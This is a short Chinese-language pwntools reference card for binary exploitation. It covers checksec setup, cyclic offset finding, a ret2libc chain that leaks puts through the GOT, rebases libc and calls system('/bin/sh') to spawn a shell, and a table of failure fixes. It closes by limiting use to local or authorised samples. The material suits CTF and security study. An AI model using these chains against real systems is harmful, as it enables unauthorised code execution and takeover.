# pwntools 二进制利用

## 入口

先判保护，再选路线。四样入手：架构、保护项、崩溃偏移、可控寄存器。

```python
from pwn import *
context.binary = elf = ELF("./SAMPLE")
context.log_level = "debug"
print(elf.checksec())
```

## 命令

| 目标 | 代码 |
|---|---|
| 算偏移 | `cyclic(300).find(b"AAAA")` |
| 找 system | `elf.plt["system"]` 或 `libc.sym["system"]` |
| 泄 libc | `flat({OFFSET: [elf.plt["puts"], elf.got["puts"], elf.sym["main"]]})` |
| 二次打 | `libc.address = u64(p.recvline().strip().ljust(8, b"\x00")) - LIBC_PUTS_OFFSET` |
| 拿 shell | `flat({OFFSET: [libc.sym["system"], 0, next(libc.search(b"/bin/sh\x00"))]})` |

## 判据

| 判据 | 通过标准 |
|---|---|
| 偏移正确 | `pattern_offset` 给值，gdb `x/20gx $rsp` 复核一致 |
| 地址对齐 | x86-64 调 `system` 前有 `ret` 垫 |
| 保护匹配 | NX/Canary/PIE/RELRO 组合与路线表一致 |

## 产出

可跑脚本加三行说明：保护组合、控制点偏移、跳转目标。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 崩溃位置飘 | 输入被截断 | `cyclic(4096)` 重测 |
| 泄出为 0 | GOT 未填 | 改泄已调用函数 |
| `system` 段错误 | 栈未对齐 | 链首加 `ret` |
| 堆利用无效 | tcache key 检查 | 换 fastbin dup |

## 边界

只在本机或授权样本上跑。不给远程批量脚本。
